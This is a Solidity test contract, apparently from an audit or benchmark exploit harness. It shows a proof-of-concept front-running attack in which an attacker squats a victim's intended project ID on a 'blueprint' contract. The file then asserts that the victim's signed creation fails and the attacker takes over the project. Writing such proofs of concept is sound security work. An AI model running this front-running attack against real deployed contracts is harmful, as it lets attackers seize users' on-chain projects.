// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9115_L08_r3 is ExhibitHarness {
    address victim = vm.addr(0xA11CE);
    address attacker = makeAddr("attacker");

    function _signProj(bytes32 pid, string memory param) internal view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestProposalDigest(pid, param, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_specific_timing", 1);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pidA = keccak256("victim intended project A");
        bytes32 pidB = keccak256("victim probe project B");
        string memory param = "cmVjUGFyYW0=";

        // probe before: victim's signed project creation succeeds
        bytes memory dataBefore = abi.encodeWithSelector(
            blueprint.createProjectIDAndProposalRequestWithSig.selector,
            pidB, param, "app.crestal.network", _signProj(pidB, param)
        );
        vm.prank(victim);
        bool okBefore = _probe("createProject", address(blueprint), dataBefore);
        assertTrue(okBefore, "probe before failed");

        // attack: attacker front-runs and squats the victim's intended projectId
        vm.prank(attacker);
        blueprint.createProjectIDAndProposalRequest(pidA, param, "app.crestal.network");

        // probe after: victim's fresh signed creation for pidA is blocked
        bytes memory dataAfter = abi.encodeWithSelector(
            blueprint.createProjectIDAndProposalRequestWithSig.selector,
            pidA, param, "app.crestal.network", _signProj(pidA, param)
        );
        vm.prank(victim);
        bool okAfter = _probe("createProject", address(blueprint), dataAfter);
        assertFalse(okAfter, "victim request still succeeded after squat");

        // assert the harmful effect: attacker owns the project state
        assertEq(blueprint.getLatestUserProjectID(attacker), pidA, "attacker did not take over project");
    }
}
